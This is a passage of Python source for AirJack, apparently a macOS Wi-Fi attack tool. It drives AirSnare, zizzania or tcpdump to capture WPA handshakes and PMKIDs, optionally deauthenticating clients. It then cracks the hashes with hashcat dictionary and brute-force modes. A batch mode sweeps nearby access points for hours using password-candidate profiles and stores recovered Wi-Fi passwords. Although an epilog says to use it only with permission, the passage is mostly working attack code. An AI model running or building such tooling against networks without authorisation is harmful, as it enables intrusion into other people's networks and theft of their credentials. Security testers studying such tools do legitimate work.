                    cmd.append('-n')
                if self.capture_tool == 'zizzania':
                    if self.args.verbose:
                        cmd.append('-v')
                else:
                    cmd.append('-vvv' if self.args.verbose else '-v')

            if self.args.verbose:
                self.log.debug(f"Running command: {' '.join(cmd)}")

            # Launch AirSnare and stream its output.
            #
            # Design note — why a reader thread instead of readline() in a loop:
            # readline() is a blocking call. During passive captures with no nearby
            # clients, AirSnare can run silently for minutes. A blocking readline()
            # in the main loop makes the timeout check unreachable and causes the
            # tool to appear frozen. A daemon reader thread drains stdout into a
            # queue; the main loop uses queue.get(timeout=0.5) which unblocks every
            # 0.5 s so the elapsed-time check always fires on schedule.
            reader = None
            try:
                # Keep the same terminal session for sudo's credential cache.
                # Set the process group in a fresh interpreter, avoiding
                # preexec_fn in a parent with the sudo renewal thread running.
                launcher = 'import os\nimport sys\nos.setpgrp()\nos.execvp(sys.argv[1], sys.argv[1:])\n'
                process = subprocess.Popen(
                    [sys.executable, '-c', launcher] + cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,  # merge stderr into stdout pipe
                    text=True,
                    bufsize=1,                 # line-buffered (requires text=True)
                    universal_newlines=True,
                )

                # Background reader thread: drain stdout → queue until EOF.
                output_queue: queue.Queue = queue.Queue()

                def _enqueue_output(stream: Any, q: queue.Queue) -> None:
                    """Push lines from *stream* to *q*; sentinel None signals EOF."""
                    try:
                        for raw in iter(stream.readline, ''):
                            q.put(raw)
                    finally:
                        q.put(None)  # EOF sentinel consumed by main loop

                reader = threading.Thread(
                    target=_enqueue_output,
                    args=(process.stdout, output_queue),
                    daemon=True,   # killed automatically when main thread exits
                )
                reader.start()

                # Session state for diagnostics and early-exit decisions.
                start_time = time.monotonic()
                timeout_seconds = self.args.capture_timeout
                if deadline is not None:
                    timeout_seconds = max(0, min(timeout_seconds, deadline - start_time))
                capture_deadline = float(timeout_seconds)
                handshake_grace = getattr(self.args, 'handshake_grace', None)
                stopped_early = False
                clients_seen: set = set()
                deauth_sent = 0
                handshake_found = False
                next_validation_time = 0.0
                next_progress_time = 0.0
                last_checked_size = -1

                print(f"[INFO] Capture timeout: {timeout_seconds:g} seconds\n")

                # Main output/timeout loop.
                # queue.get(timeout=0.5) blocks for at most 0.5 s, so the elapsed
                # check fires every half-second even when AirSnare is quiet.
                while True:
                    if self.batch_stop_event is not None and self.batch_stop_event.is_set():
                        raise KeyboardInterrupt
                    elapsed = time.monotonic() - start_time
                    can_validate = self.capture_tool == 'tcpdump' or handshake_found
                    validation_due = elapsed >= next_validation_time or elapsed >= capture_deadline
                    if can_validate and elapsed < timeout_seconds and validation_due:
                        next_validation_time = elapsed + 2
                        capture_size = os.path.getsize(self.capture_file) if exists(self.capture_file) else 0
                        if capture_size > 0 and capture_size != last_checked_size:
                            last_checked_size = capture_size
                            current_hashes = self._convert_captures(
                                bssids, quiet=True, timeout=min(30, timeout_seconds - elapsed))
                            previous_count = len(verified_hashes)
                            newly_completed = [bssid for bssid in current_hashes if bssid not in verified_hashes]
                            verified_hashes.update(current_hashes)
                            handshake_found = handshake_found or bool(verified_hashes)
                            if len(verified_hashes) > previous_count:
                                for bssid in newly_completed:
                                    self.log.info(f"Usable handshake or PMKID verified for {bssid}")
                                if on_verified is not None:
                                    on_verified({bssid: verified_hashes[bssid] for bssid in newly_completed})
                                print(f"\nUsable hashes verified for {len(verified_hashes)}/{len(bssids)} APs")
                                if handshake_grace is not None:
                                    capture_deadline = min(timeout_seconds,
                                                           time.monotonic() - start_time + handshake_grace)
                            if len(verified_hashes) == len(bssids):
                                print("\n✓ ALL TARGET HANDSHAKES VERIFIED! Finishing capture...")
                                stopped_early = True
                                break
                    elapsed = time.monotonic() - start_time
                    if elapsed >= next_progress_time:
                        next_progress_time = elapsed + 10
                        capture_size = os.path.getsize(self.capture_file) if exists(self.capture_file) else 0
                        remaining = max(0, capture_deadline - elapsed)
                        self.log.info(
                            f"Capture progress on channel {channel_number}, elapsed {elapsed:.0f}s, "
                            f"remaining {remaining:.0f}s, data {capture_size / 1024:.1f} KiB, "
                            f"verified {len(verified_hashes)}/{len(bssids)}, "
                            f"waiting {len(bssids) - len(verified_hashes)} APs")
                    if elapsed >= capture_deadline:
                        if capture_deadline < timeout_seconds:
                            print(f"\n[CHANNEL] No newly completed AP during the {handshake_grace}s grace period")
                        else:
                            print(f"\n[TIMEOUT] Capture reached {timeout_seconds:g} seconds")
                        print("\n" + "="*70)
                        print("Diagnostics:")
                        print("="*70)
                        if self.capture_tool != 'tcpdump':
                            print(f"  • Clients discovered: {len(clients_seen)}")
                            print(f"  • Deauth frames sent: {deauth_sent}")
                            print(f"  • Handshake detected: {handshake_found}")
                        print(f"  • APs with verified hashes: {len(verified_hashes)}/{len(bssids)}")

                        if self.capture_tool == 'tcpdump':
                            print("\nThe capture window ended with some target hashes still missing.")
                        elif deauth_sent == 0 and self.args.deauth:
                            print("\n⚠️  WARNING: No deauth frames were sent!")
                            print("  Possible causes:")
                            print("  1. AirSnare lacks permissions for packet injection")
                            print("  2. macOS interface doesn't support injection")
                            print("  3. Clients are not responding to deauth")
                        elif len(clients_seen) == 0:
                            print("\n⚠️  WARNING: No clients discovered!")
                            print("  The network may have no active clients")
                        else:
                            print("\n⚠️  Some targets have no usable hash in this capture")
                            print("  Possible causes:")
                            print("  1. Clients are not reconnecting")
                            print("  2. Handshake packets are being missed")
                            print("  3. Network uses WPA3-only (not supported)")

                        print("\nRecommendations:")
                        print("  • Try again during peak hours (more client activity)")
                        print("  • Ensure you're close to the access point")
                        print("  • Check if network is WPA2 (not WPA3-only)")
                        print("="*70)

                        stopped_early = True
                        break

                    # Try to fetch the next line; yield control after 0.5 s if
                    # no output arrived (allows the timeout check above to fire).
                    try:
                        raw_line = output_queue.get(timeout=0.5)
                    except queue.Empty:
                        # No output yet; bail out if AirSnare already exited.
                        if process.poll() is not None:
                            break
                        continue

                    if raw_line is None:   # EOF sentinel from reader thread
                        break

                    line = raw_line.rstrip()
                    print(f"[{self.capture_tool}] {line}")

                    # --- Parse AirSnare diagnostic output ---
                    #
                    # AirSnare writes to stderr; we redirect it to stdout via
                    # stderr=STDOUT. When output is a pipe (not a TTY), AirSnare
                    # omits ANSI colours, so prefixes are plain ASCII:
                    #
                    #   [+] message   INFO  level (visible with -v or higher)
                    #   [*] message   DEBUG level (visible with -vvv or higher)
                    #   [!] message   ERROR level (always visible)
                    #
                    # Source references are to the AirSnare C source.

                    # "[+] New client AA:BB:CC:DD:EE:FF @ CC:DD:... $'SSID'"
                    # dissector.c: zz_info("New client %s @ %s $'%s'", station, bssid, ssid)
                    # parts[3] is the station MAC address.
                    if 'New client' in line:
                        parts = line.split()
                        if len(parts) >= 4:
                            clients_seen.add(parts[3])

                    # "[*] Deauthenticating AA:BB:... @ CC:DD:..."
                    # killer.c: zz_debug("Deauthenticating %s @ %s", station, bssid)
                    # Only visible when -vvv is passed (DEBUG level).
                    elif 'Deauthenticating' in line:
                        deauth_sent += 1

                    # "[+] ^_^ Full handshake for AA:BB:... @ CC:DD:... $'SSID'"
                    # "[+] ^_^ PMKID for AA:BB:... @ CC:DD:... $'SSID': WPA*01*..."
                    # dissector.c: zz_info("^_^ Full handshake ...") / zz_info("^_^ PMKID ...")
                    elif '^_^ Full handshake' in line or '^_^ PMKID' in line:
                        handshake_found = True
                        print("\nHandshake detected. Validating the capture while listening...")

                    # "[!] Packet injection failed (...) — built-in Wi-Fi adapters on macOS
                    #      do not support monitor-mode injection; use passive mode (-n) or
                    #      an external USB adapter"
                    # killer.c: zz_error() on pcap_inject() failure
                    elif 'Packet injection failed' in line:
                        print("\n⚠️  Packet injection not supported on this adapter.")
                        print("   Use passive mode (remove -d flag) or an external USB Wi-Fi adapter.")
                        print("   See: https://github.com/rtulke/airsnare#packet-injection-deauth")

                # AirSnare exited normally (EOF on stdout).
                if stopped_early and process.poll() is None:
                    self._stop_capture_process(process)
                return_code = process.wait(timeout=5)
                if return_code != 0 and not stopped_early:
                    self.log.error(f"AirSnare exited with code {return_code}")

            except KeyboardInterrupt:
                self.log.warning("\nCapture interrupted by user")
                # process.terminate() only signals the sudo wrapper, leaving
                # the airsnare child orphaned in RFMON mode. Kill the entire
                # process group (sudo + airsnare) so nothing is left behind.
                if process is not None:
                    self._stop_capture_process(process)
                if self.batch_mode:
                    raise
                return {}
            finally:
                if process is not None and process.poll() is None:
                    self._stop_capture_process(process)
                if reader is not None:
                    reader.join(timeout=1)
                if process is not None and process.stdout is not None:
                    process.stdout.close()

            final_hashes = self._convert_captures(bssids)
            newly_completed = {bssid: rows for bssid, rows in final_hashes.items()
                               if bssid not in verified_hashes}
            verified_hashes.update(final_hashes)
            if on_verified is not None and newly_completed:
                on_verified(newly_completed)
            return verified_hashes

        except Exception as e:
            self.log.error(f"Error during capture: {e}")
            return verified_hashes

    def _convert_capture(self, bssid: str, quiet: bool = False) -> bool:
        """Validate a fresh conversion for one target AP."""
        return bssid.lower() in self._convert_captures([bssid], quiet=quiet)

    @staticmethod
    def _strip_radiotap_padding(raw: bytes) -> bytes:
        """Remove capture-only MAC alignment bytes while preserving frame data."""
        if len(raw) < 8:
            return raw
        header_length = int.from_bytes(raw[2:4], 'little')
        first_present = int.from_bytes(raw[4:8], 'little')
        if header_length < 8 or header_length + 2 > len(raw) or not first_present & 2:
            return raw
        fields_offset = 8
        present = first_present
        while present & 0x80000000:
            if fields_offset + 4 > header_length:
                return raw
            present = int.from_bytes(raw[fields_offset:fields_offset + 4], 'little')
            fields_offset += 4
        flags_offset = fields_offset
        if first_present & 1:
            flags_offset = ((fields_offset + 7) & ~7) + 8
        if flags_offset >= header_length or not raw[flags_offset] & 0x20:
            return raw
        frame_control = int.from_bytes(raw[header_length:header_length + 2], 'little')
        if frame_control & 0x000c != 0x0008:
            return raw
        mac_header_length = 24
        if frame_control & 0x0300 == 0x0300:
            mac_header_length += 6
        if frame_control & 0x0080:
            mac_header_length += 2
            if frame_control & 0x8000:
                mac_header_length += 4
        padding_length = -mac_header_length % 4
        payload_offset = header_length + mac_header_length
        if payload_offset + padding_length > len(raw):
            return raw
        prefix = bytearray(raw[:payload_offset])
        prefix[flags_offset] &= ~0x20
        return bytes(prefix) + raw[payload_offset + padding_length:]

    @classmethod
    def _normalize_capture_padding(cls, capture_file: str, output_dir: str) -> Optional[str]:
        """Build a converter snapshot when a classic radiotap PCAP has padding."""
        from scapy.utils import RawPcapReader, RawPcapWriter

        with open(capture_file, 'rb') as source:
            magic = source.read(4)
        if magic not in (b'\xd4\xc3\xb2\xa1', b'\xa1\xb2\xc3\xd4',
                         b'\x4d\x3c\xb2\xa1', b'\xa1\xb2\x3c\x4d'):
            return None
        temporary_capture = None
        changed = False
        try:
            with RawPcapReader(capture_file) as reader:
                if reader.linktype != 127:
                    return None
                descriptor, temporary_capture = tempfile.mkstemp(
                    prefix='.airjack-padding-', suffix='.pcap', dir=output_dir)
                os.close(descriptor)
                writer = RawPcapWriter(temporary_capture, linktype=reader.linktype,
                                       snaplen=reader.snaplen, nano=reader.nano)
                try:
                    writer.write_header(None)
                    for raw, metadata in reader:
                        normalized = cls._strip_radiotap_padding(raw)
                        changed = changed or normalized != raw
                        removed = len(raw) - len(normalized)
                        writer.write_packet(normalized, sec=metadata.sec, usec=metadata.usec,
                                            caplen=len(normalized), wirelen=metadata.wirelen - removed)
                finally:
                    writer.close()
            if changed:
                return temporary_capture
            return None
        except BaseException:
            changed = False
            raise
        finally:
            if temporary_capture is not None and not changed:
                os.remove(temporary_capture)

    def _convert_captures(self, bssids: List[str], quiet: bool = False,
                          timeout: float = 30) -> Dict[str, List[str]]:
        """Validate a fresh conversion and publish hashes for target APs."""
        if not exists(self.capture_file) or os.path.getsize(self.capture_file) == 0:
            if not quiet:
                self.log.error(f"Capture file is missing or empty: {self.capture_file}")
            return {}

        output_dir = dirname(abspath(self.hashcat_file))
        descriptor, temporary_file = tempfile.mkstemp(
            prefix='.airjack-', suffix='.hc22000', dir=output_dir)
        os.close(descriptor)
        report_file = os.path.splitext(self.hashcat_file)[0] + '.conversion.log'
        temporary_capture = None

        try:
            if not quiet:
                self.log.info("Converting capture to hashcat format...")
            temporary_capture = self._normalize_capture_padding(self.capture_file, output_dir)
            conversion_input = temporary_capture or self.capture_file
            command = [self.hcxpcapngtool_path, '-o', temporary_file, conversion_input]
            self.log.debug(f"Running command: {' '.join(command)}")
            try:
                result = subprocess.run(command, capture_output=True, text=True, timeout=timeout)
            except subprocess.TimeoutExpired:
                if not quiet:
                    self.log.error("Capture conversion timed out.")
                return {}
            with open(report_file, 'w', encoding='utf-8') as report:
                report.write(result.stdout or '')
                report.write(result.stderr or '')

            if result.returncode != 0:
                if not quiet:
                    self.log.error(f"Conversion failed. Diagnostic report: {report_file}")
                return {}

            targets = {bssid.lower().replace(':', ''): bssid.lower() for bssid in bssids}
            target_hashes = {}
            if exists(temporary_file):
                with open(temporary_file, encoding='utf-8', errors='replace') as hashes:
                    for line in hashes:
                        fields = line.rstrip().split('*')
                        if len(fields) > 3 and fields[0] == 'WPA' and fields[3].lower() in targets:
                            bssid = targets[fields[3].lower()]
                            target_hashes.setdefault(bssid, []).append(line.rstrip() + '\n')
            if not target_hashes:
                if not quiet:
                    self.log.error(f"No usable target hashes. Diagnostic report: {report_file}")
                return {}

            if self.batch_mode:
                with open(temporary_file, 'w', encoding='utf-8') as hashes:
                    for rows in target_hashes.values():
                        hashes.writelines(rows)
            os.replace(temporary_file, self.hashcat_file)
            if not quiet:
                self.log.info("Handshake ready for cracking.")
            return target_hashes
        finally:
            if exists(temporary_file):
                os.remove(temporary_file)
            if temporary_capture is not None and exists(temporary_capture):
                os.remove(temporary_capture)
    
    def crack_capture(self, hashcat_file: Optional[str] = None,
                      stop_event: Optional[threading.Event] = None,
                      task: Optional[Any] = None) -> bool:
        """Crack the captured handshake.

        An explicit hash path keeps a background task independent of the
        capture files selected by the main thread.

        Returns:
            bool: True if successful, False otherwise
        """
        hashcat_file = self.hashcat_file if hashcat_file is None else hashcat_file
        if not exists(hashcat_file):
            self.log.error(f"Capture file not found: {hashcat_file}")
            return False
            
        # Ask user to select a cracking method from menu
        if self.args.mode is None:
            options = PrettyTable(['Number', 'Mode'])
            modes = ['Dictionary', 'Brute-force', 'Manual']
            for i, mode in enumerate(modes):
                options.add_row([i + 1, mode])
            print("\n" + str(options))
            
            try:
                method = int(input('\nSelect an attack mode: '))
                if method < 1 or method > 3:
                    self.log.error("Invalid selection")
                    return False
            except ValueError:
                self.log.error("Invalid input. Please enter a number.")
                return False
        else:
            method = int(self.args.mode)
        
        # Get the wordlist or pattern
        if method == 1:  # Dictionary attack
            if self.args.wordlist is None:
                wordlist = input('\nInput a wordlist path: ')
                if not exists(wordlist):
                    self.log.error(f"Wordlist not found: {wordlist}")
                    return False
            else:
                wordlist = self.args.wordlist
                if not exists(wordlist):
                    self.log.error(f"Wordlist not found: {wordlist}")
                    return False
                    
            self.log.info(f"Starting dictionary attack using: {wordlist}")
            
            if self.args.dry_run:
                self.log.info("DRY RUN: Would run hashcat dictionary attack (skipped)")
                return True
                
            # Build command
            cmd = [self.hashcat_path, '-m', '22000', hashcat_file, wordlist]
            if self.args.optimize:
                cmd.append('-O')
                
            # Run hashcat for dictionary attack
            return self._run_hashcat(cmd, hashcat_file=hashcat_file, stop_event=stop_event, task=task)
            
        elif method == 2:  # Brute-force attack
            # Get the brute-force pattern
            if self.args.pattern is None:
                pattern = input('\nInput a brute-force pattern: ')
            else:
                pattern = self.args.pattern
                
            self.log.info(f"Starting brute-force attack using pattern: {pattern}")
            
            if self.args.dry_run:
                self.log.info("DRY RUN: Would run hashcat brute-force attack (skipped)")
                return True
                
            # Build command
            cmd = [self.hashcat_path, '-m', '22000', '-a', '3', hashcat_file, pattern]
            if self.args.optimize:
                cmd.append('-O')
                
            # Run hashcat for brute-force attack
            return self._run_hashcat(cmd, hashcat_file=hashcat_file, stop_event=stop_event, task=task)
            
        elif method == 3:  # Manual mode
            self.log.info(f"Manual mode selected. Run hashcat against: {hashcat_file}")
            print(f"\nRun hashcat against: {hashcat_file}")
            print(f"Example command: {self.hashcat_path} -m 22000 {hashcat_file} <wordlist>")
            return True
            
        return False
    
    def _run_hashcat(self, cmd: List[str], hashcat_file: Optional[str] = None,
                     stop_event: Optional[threading.Event] = None, task: Optional[Any] = None,
                     preempt_event: Optional[threading.Event] = None,
                     deadline: Optional[float] = None, slice_seconds: Optional[float] = None,
                     rotate: Optional[Callable[[], bool]] = None) -> bool:
        """Run hashcat with the given command.
        
        Args:
            cmd: Hashcat command to run
            
        Returns:
            bool: True if successful, False otherwise
        """
        hashcat_file = self.hashcat_file if hashcat_file is None else hashcat_file
        cmd = list(cmd)
        if self.args.hashcat_virtmulti > 1:
            cmd += ['--backend-ignore-metal', '--backend-devices-virtmulti', str(self.args.hashcat_virtmulti),
                    '--backend-devices-virthost', '1']
        batch_directory = self.batch_directory
        if stop_event is not None and stop_event.is_set():
            return False
        if self.batch_mode:
            cmd += ['--status', '--status-timer', '10']
        recovery_detected = None
        if self.batch_mode and batch_directory:
            ap_dir = dirname(hashcat_file)
            potfile = self._potfile_for_result(task.result if task is not None else None)
            session_name = f"airjack-{os.path.basename(batch_directory)}-{os.path.basename(ap_dir)}"
            if task is not None:
                session_name += '-' + task.key
            restore_file = task.restore_file if task is not None else join(ap_dir, 'hashcat.restore')
            cmd += ['--session', session_name,
                    '--restore-file-path', restore_file,
                    '--potfile-path', potfile,
                    '--outfile', join(ap_dir, 'recovered.txt'), '--outfile-format', '2']
            output_file = Path(ap_dir) / 'recovered.txt'
            def output_signature():
                try:
                    info = output_file.stat()
                    return info.st_size, info.st_mtime_ns
                except OSError:
                    return None
            previous_output = output_signature()
            def recovery_detected():
                current = output_signature()
                return current is not None and current[0] > 0 and current != previous_output

        if self.args.verbose:
            self.log.debug(f"Running command: {' '.join(cmd)}")
            
        hashcat_process = None
        try:
            if self.batch_mode:
                def save_launch():
                    self._active_process = {'session': session_name, 'hash_file': hashcat_file, 'launching': True}
                    if self._save_offline_state:
                        self._save_offline_state()
                def save_process(identity):
                    self._active_process = dict(identity, session=session_name, hash_file=hashcat_file) if identity else None
                    if self._save_offline_state:
                        self._save_offline_state()
                def save_tick():
                    if self.offline_scheduler:
                        with self.offline_scheduler.condition:
                            self.log.info('Offline queues: %d default/dictionary APs, %d extended/fallback APs waiting',
                                          len(self.offline_scheduler._dictionary_candidates()),
                                          len(self.offline_scheduler._fallback_candidates()))
                    if self._save_offline_state:
                        self._save_offline_state()
                outcome = self.offline_runner.run(
                    cmd, stop_event=stop_event, preempt_event=preempt_event,
                    restore_file=restore_file if batch_directory else None,
                    resume=bool(task and task.resume), deadline=deadline,
                    slice_seconds=slice_seconds, rotate=rotate,
                    on_output=lambda line: self.log.info('[hashcat] %s', line),
                    on_process=save_process if batch_directory else None, on_tick=save_tick,
                    on_launch=save_launch if batch_directory else None,
                    recovery_detected=recovery_detected)
                self.last_hashcat_outcome = outcome
                self.last_hashcat_returncode = outcome.returncode
                if outcome.status in ('paused', 'interrupted'):
                    return outcome.status == 'paused'
                return_code = outcome.returncode
                error_output = outcome.error
                if outcome.status == 'failed':
                    self.log.error('Hashcat task failed (code %s): %s', return_code, error_output)
                    return False
                if batch_directory and outcome.status == 'recovered':
                    if not self._export_recovered(hashcat_file, potfile=potfile):
                        self.last_hashcat_outcome = TaskOutcome(
                            'failed', return_code, error='Could not export recovered password')
                        self.log.error('Could not export recovered passwords')
                        return False
                    if task is not None:
                        task.result['recovered_file'] = join(dirname(hashcat_file), 'recovered.txt')
                    return True
            else:
                process = subprocess.run(
                    cmd,
                    stdout=None if self.args.verbose else subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                )
                return_code = process.returncode
                error_output = process.stderr
            self.last_hashcat_returncode = return_code
            if (return_code == 1 and self.batch_mode and batch_directory
                    and exists(potfile)
                    and self._export_recovered(hashcat_file, potfile=potfile)):
                self.last_hashcat_outcome = TaskOutcome('recovered', return_code)
                if task is not None:
                    task.result['recovered_file'] = join(dirname(hashcat_file), 'recovered.txt')
            
            if return_code != 0 and return_code != 1:
                # Return code 1 is often used by hashcat to indicate normal completion
                self.log.error(f"Hashcat error (code {return_code}): {error_output}")
                return False

            return True
            
        except Exception as e:
            self.log.error(f"Error running hashcat: {e}")
            return False
        finally:
            if hashcat_process is not None and hashcat_process.poll() is None:
                self._stop_capture_process(hashcat_process)
    
    def cleanup(self) -> None:
        """Clean up sensitive files."""
        if self.args.cleanup:
            sensitive_files = [self.capture_file, self.hashcat_file]
            for file in sensitive_files:
                if self.batch_mode:
                    try:
                        if self.batch_directory is None:
                            raise ValueError('Batch cleanup has no active run directory')
                        file = confined_artifact_path(self.batch_directory, file)
                    except ValueError as error:
                        self.log.error('Cannot clean up artifact: %s', error)
                        continue
                if exists(file):
                    try:
                        os.remove(file)
                        self.log.info(f"Removed file: {file}")
                    except Exception as e:
                        self.log.error(f"Failed to remove {file}: {e}")
    
    def run(self) -> int:
        """Run the main program flow.

        Returns:
            int: Exit code (0 for success, non-zero for failure)
        """
        exit_code = 1  # Default to error

        try:
            if self.batch_mode:
                if self.args.dry_run or self.args.offline:
                    return self.run_batch()
                if not self.sudo_session.ensure():
                    return 1
            # Request location permission for WiFi scanning
            if not self.request_location_permission():
                return 1

            if self.batch_mode:
                return self.run_batch()

            # Scan for networks (with retry loop)
            while True:
                if not self.scan_networks():
                    return 1

                # Select a network
                network_idx = self.select_network()

                if network_idx == -2:
                    # User requested rescan
                    continue
                elif network_idx < 0:
                    # User canceled
                    return 1
                else:
                    # Valid selection, break out of loop
                    break

            # Capture handshake
            selected_network = self.networks[network_idx]
            self.log.info(f"Selected network: {selected_network['ssid']} ({selected_network['bssid']})")

            if not self.capture_network(selected_network['bssid'], selected_network['channel_object']):
                return 1

            # Crack the capture
            if not self.args.capture_only and not self.crack_capture():
                return 1

            # Clean up if requested
            self.cleanup()

            exit_code = 0  # Success
            return exit_code

        finally:
            try:
                if self.saved_ssid and not self.args.dry_run:
                    if self.batch_mode:
                        self.log.info(f"Restoring original Wi-Fi: {self.saved_ssid}")
                        self.reconnect_to_network(self.saved_ssid)
                    else:
                        print("\n" + "="*70)
                        print("Reconnect to Original Network")
                        print("="*70)
                        print(f"\nYou were disconnected from: {self.saved_ssid}")
                        print("Would you like to reconnect now? [Y/n]: ", end="", flush=True)
                        try:
                            user_input = input().strip().lower()
                            if user_input in ['', 'y', 'yes']:
                                self.reconnect_to_network(self.saved_ssid)
                            else:
                                print("Skipping reconnection - you can manually reconnect via System Settings")
                        except (KeyboardInterrupt, EOFError):
                            print("\nSkipping reconnection - you can manually reconnect via System Settings")
            finally:
                self.sudo_session.close()


def setup_argparse() -> argparse.ArgumentParser:
    """Set up argument parser with all available options.
    
    Returns:
        argparse.ArgumentParser: Configured argument parser
    """
    parser = argparse.ArgumentParser(
        description="AirJack is a WiFi Security Testing Tool for macOS",
        epilog="WARNING: Only use on networks you own or have explicit permission to test!"
    )
    
    # Config file options
    config_group = parser.add_argument_group('Configuration Options')
    config_group.add_argument('-c', '--config', 
                      help='Path to configuration file')
    config_group.add_argument('-C', '--create-config', metavar='PATH',
                      help='Create a default configuration file at the specified path')
    
    # Tool paths
    parser.add_argument('--hashcat-path', default=None,
                      help='Path to hashcat executable (default: from config or ~/hashcat/hashcat)')
    parser.add_argument('--hashcat-virtmulti', type=positive_seconds, default=None, metavar='COUNT',
                        help='Use COUNT virtual OpenCL instances on the GPU (default: 1); keeps task restore positions')
    parser.add_argument('--airsnare-path', default=None,
                      help='Path to airsnare executable (default: from config or ~/airsnare/src/airsnare)')
    parser.add_argument('--zizzania-path', default=None,
                      help='Path to zizzania executable (default: from config or ~/zizzania/src/zizzania)')
    parser.add_argument('--capture-tool', choices=['airsnare', 'zizzania', 'tcpdump'], default=None,
                      help='Capture backend (batch passive default: packet-buffered tcpdump)')
    
    # Network selection
    parser.add_argument('-i', '--interface', default=None,
                      help='Network interface to use (default: from config or auto-detect)')
    selection = parser.add_mutually_exclusive_group()
    selection.add_argument('-n', '--network-index', type=int, default=None,
                      help='Select network by index (skips interactive selection)')
    selection.add_argument('--batch', nargs='*', type=parse_bssid, metavar='BSSID',
                      help='Capture same-channel APs together, strongest groups first, and guess offline as hashes arrive; omit BSSIDs to use scan results')
    parser.add_argument('--resume', nargs='?', const='latest', default=None, metavar='DIR',
                      help='Resume a batch run; omit DIR for the latest saved run under --output-dir (implies --batch)')
    parser.add_argument('--results', nargs='?', const='latest', default=None, metavar='DIR',
                        help='Show saved Wi-Fi names, BSSIDs and passwords without running any capture or guessing')
    parser.add_argument('--offline', action='store_true',
                        help='Guess only from a saved run, sharing its checkpoints; implies --resume latest if omitted')
    parser.add_argument('--recapture', action='append', type=parse_bssid, metavar='BSSID',
                        help='Start a fresh capture/password attempt for this saved AP while other APs continue; repeatable')
    parser.add_argument('--exclude-ssid', action='append', default=None, metavar='SSID',
                      help='Exclude an SSID and its 5G suffix variants from batch mode (default: HUAWEI_WLAN)')
    parser.add_argument('--output-dir', default=join(BASE_DIR, 'captures'), metavar='DIR',
                      help='Parent directory for batch runs and default resume lookup (default: project captures/)')
    parser.add_argument('--rounds', type=nonnegative_rounds, default=None, metavar='COUNT',
                      help='Maximum batch rounds, rescanning before each round (0: repeat until the time limit, default: 0)')
    parser.add_argument('--run-hours', type=positive_hours, default=None, metavar='HOURS',
                      help='Batch scan/capture time limit in hours (default: 24); then finish queued guessing tasks')

    # Capture options
    parser.add_argument('-d', '--deauth', action='store_true',
                      help='Enable deauthentication (default: from config or disabled)')
    parser.add_argument('--capture-file', default=None,
                      help='Output capture file (default: from config or capture.pcap)')
    parser.add_argument('--hashcat-file', default=None,
                      help='Output hashcat file (default: from config or capture.hc22000)')
    parser.add_argument('--capture-timeout', type=positive_seconds, default=None, metavar='SECONDS',
                      help='Maximum capture time per channel group (default: from config or 600 seconds)')
    parser.add_argument('--handshake-grace', type=positive_seconds, default=None, metavar='SECONDS',
                      help='After partial success, switch after SECONDS without a newly completed AP, within the capture timeout')
    parser.add_argument('--capture-only', action='store_true',
                      help='Save captures without running password guessing')
    
    # Cracking options
    parser.add_argument('-m', '--mode', type=int, choices=[1, 2, 3], default=None,
                      help='Attack mode: 1=Dictionary, 2=Brute-force, 3=Manual')
    parser.add_argument('-w', '--wordlist', default=None,
                      help='Path to wordlist for dictionary attack')
    parser.add_argument('-p', '--pattern', default=None,
                      help='Pattern for brute-force attack')
    parser.add_argument('-o', '--optimize', action='store_true',
                      help='Enable hashcat optimization (default: from config or disabled)')
    fallback = parser.add_mutually_exclusive_group()
    fallback.add_argument('--no-extended-wordlists', '--no-bruteforce-fallback', dest='bruteforce_fallback', action='store_false', default=None,
                          help='Disable cn extended stages 7-10 (or numeric fallback in the legacy profile)')
    fallback.add_argument('--extended-wordlists', '--bruteforce-fallback', dest='bruteforce_fallback', action='store_true',
                          help='Enable ordered extended stages after defaults (batch dictionary default)')
    parser.add_argument('--candidate-profile', choices=['cn', 'legacy'], default=None,
                        help='Batch dictionary pipeline: cn defaults 1-6 then extensions 7-10 (default), or legacy numeric fallback')
    parser.add_argument('--candidate-year', type=int, default=None, metavar='YEAR',
                        help='Last year for generated dates (1900-2100); current year on a new run, saved year on resume')
    parser.add_argument('--factory-profile', dest='factory_profiles', type=parse_factory_profile,
                        action='append', default=None, metavar='BSSID=FORMAT',
                        help='Verified label format for one AP: ' + ', '.join(FACTORY_FORMATS))
    parser.add_argument('--reset-offline-progress', action='store_true',
                        help='Restart cn offline stages on this invocation, keeping captures and recovered results')
    parser.add_argument('--fallback-min-digits', type=positive_seconds, default=None, metavar='COUNT',
                        help='Legacy profile only: minimum numeric fallback length (default: 8)')
    parser.add_argument('--fallback-max-digits', type=positive_seconds, default=None, metavar='COUNT',
                        help='Legacy profile only: maximum numeric fallback length (default: 10)')
    parser.add_argument('--fallback-slice', type=positive_seconds, default=None, metavar='SECONDS',
                        help='Time slice before rotating equal-priority offline tasks (default: 300)')

    # Misc options
    parser.add_argument('--auth-timeout', type=int, default=None,
                      help='Timeout for location authorization (default: from config or 60 seconds)')
    parser.add_argument('--cleanup', action='store_true',
                      help='Clean up sensitive files after completion (default: from config or disabled)')
    parser.add_argument('--dry-run', action='store_true',
                      help='Simulate actions without running external tools')
    parser.add_argument('--ignore-missing', action='store_true',
                      help='Ignore missing tools and continue')
    parser.add_argument('--no-banner', action='store_true',
                      help='Disable banner display')
    parser.add_argument('-v', '--verbose', action='store_true',
                      help='Enable verbose output (default: from config or disabled)')

    # Internal: monitor-mode BSSID recovery (re-invoked under sudo). Hidden.
    parser.add_argument('--mon-bssid-scan', action='store_true',
                      help=argparse.SUPPRESS)
    parser.add_argument('--mon-channels', default=None,
                      help=argparse.SUPPRESS)

    return parser


def main() -> int:
    """Main entry point for the program.
    
    Returns:
        int: Exit code (0 for success, non-zero for failure)
    """
    parser = setup_argparse()
    args = parser.parse_args()

    if args.results is not None:
        if args.resume is not None or args.offline or args.batch is not None or args.recapture:
            parser.error('--results is a read-only query; do not combine it with run or recapture options')
        try:
            directory = resolve_resume_directory(args.output_dir, args.results)
            saved = load_run_state(directory)
            print(format_recoveries(directory, read_recoveries(directory, saved['results'])), end='')
            return 0
        except (OSError, ValueError) as error:
            print(f'Cannot read saved results: {error}', file=sys.stderr)
            return 1

    # Internal subcommand: run the monitor-mode BSSID scan (as root) and emit a
    # single JSON line for the parent process. Handled before anything prints.
    if getattr(args, 'mon_bssid_scan', False):
        return _run_mon_bssid_scan_cli(args)

    # Handle config file creation if requested
    if args.create_config:
        config_manager = ConfigManager()
        if config_manager.create_default_config(args.create_config):
            print(f"Default configuration created at: {os.path.expanduser(args.create_config)}")
